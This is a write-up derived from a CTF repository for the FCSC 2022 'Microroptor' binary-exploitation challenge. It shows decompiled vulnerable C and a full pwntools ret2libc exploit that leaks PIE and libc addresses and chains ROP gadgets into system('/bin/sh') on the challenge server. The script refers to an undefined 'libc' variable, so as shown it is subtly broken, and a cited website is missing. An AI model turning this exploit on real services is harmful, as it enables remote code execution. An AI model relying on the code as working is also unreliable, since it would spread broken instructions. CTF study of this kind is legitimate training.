# Microroptor

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A87DA8C8557C3FE7`
> Repository: apoirrier/CTFs-writeups
> Original path: FCSC2022/PWN/microroptor.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/FCSC2022/PWN/microroptor.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** FCSC 2022
**Difficulty:** 

## Description

Let's first reverse the code with Ghidra. By going into the entry function, we can see the first argument of the libc_start_main: this is our main function. The main function is quite small: There is a leaked address (which will help us overcome PIE), then read reads 0x200 characters from the user but place it only in a 32 bytes buffer, so we have a buffer overflow. This is a textbook ret2libc with PIE.

## Concept

Reproduce the documented solution for Microroptor and recover the flag.

## Objective

Reproduce the documented solution for Microroptor and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Analysis
- Final exploit

## Tools

netcat, python, pwntools, gdb, ghidra

## Phases

### analysis: Analysis

Let's first reverse the code with Ghidra. By going into the entry function, we can see the first argument of the libc_start_main: this is our main function. The main function is quite small: There is a leaked address (which will help us overcome PIE), then read reads 0x200 characters from the user but place it only in a 32 bytes buffer, so we have a buffer overflow. This is a textbook ret2libc with PIE.

```c
undefined8 main(void)
{
  int iVar1;
  char local_28 [32];
  
  printf("%p\n",&PTR_s_m3t4ll1cA_00104010);
  read(0,local_28,0x200);
  iVar1 = strncmp(local_28,PTR_s_m3t4ll1cA_00104010,9);
  if (iVar1 == 0) {
    puts("Welcome back master (of puppets)!");
  }
  else {
    puts("Nope, you are no master.");
  }
  return 0;
}
```

### exploitation: Final exploit

Once I know the addresses of a couple functions like puts and printf, I can get the library used and the offsets to system and /bin/sh using this website. This enables me to call system('/bin/sh') with the same technique as above. Flag:

```python
#!/usr/bin/env python3
from pwn import *

## Launching the program (remote, local or with GDB)
elf = ELF("./microroptor")
rop = ROP(elf)

context.binary = elf
addr = "challenges.france-cybersecurity-challenge.fr"
port = 2052

def conn():
    if args.LOCAL:
        if args.GDB:
            r = process(["gdb", elf.path])
            r.recvuntil(b"gef\xe2\x9e\xa4")
            r.sendline("b system")
            r.recvuntil(b"gef\xe2\x9e\xa4")
            r.sendline("r")
        else:
            r = process([elf.path])
    else:
        r = remote(addr, port)

    return r

# OFFSET needed to overflow the buffer until the saved rip
OFFSET = b"1"*40

# address of MAIN
MAIN = 0x1178

def get_addr(sh, pie_offset, func_name):
    PUTS_PLT = elf.plt['puts'] + pie_offset
    POP_RDI = (rop.find_gadget(['pop rdi', 'ret']))[0] + pie_offset
    FUNC_GOT = elf.got[func_name] + pie_offset
    print(func_name + " GOT @ " + hex(FUNC_GOT))
    
    payload = OFFSET + p64(POP_RDI) + p64(FUNC_GOT) + p64(PUTS_PLT) + p64(MAIN+pie_offset)
    sh.sendline(payload)
    sh.recvline()

    recv = sh.recvline().strip()
    leak = u64(recv.ljust(8, "\x00".encode()))
    print("Leaked libc address,  "+func_name+": "+ hex(leak))
    if libc != "":
        libc.address = leak - libc.symbols[func_name] #Save libc base
        print("libc base @ %s" % hex(libc.address))
    
    return leak

def launch_shell(sh, printf_addr, pie_offset):
    PUTS_PLT = printf_addr + 0x1f900
    SYSTEM = printf_addr - 0xdea0
    BINSH = printf_addr + 0x133462
    POP_RDI = (rop.find_gadget(['pop rdi', 'ret']))[0] + pie_offset
    
    payload = OFFSET + p64(POP_RDI) + p64(BINSH) + p64(SYSTEM)
    sh.sendline(payload)

def main():
    r = conn()
    r.recvuntil(b"0x")
    leaked_pointer = 0x4010
    real_leaked = r.recvline().strip().decode()
    pie_offset = int(real_leaked, 16) - leaked_pointer
    
    printf_addr = get_addr(r, pie_offset, "printf")
    r.recvuntil(b"0x")
    r.recvline()
    launch_shell(r, printf_addr, pie_offset)

    r.interactive()

if __name__ == "__main__":
    main()
```

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `FCSC2022/PWN/microroptor.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/FCSC2022/PWN/microroptor.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
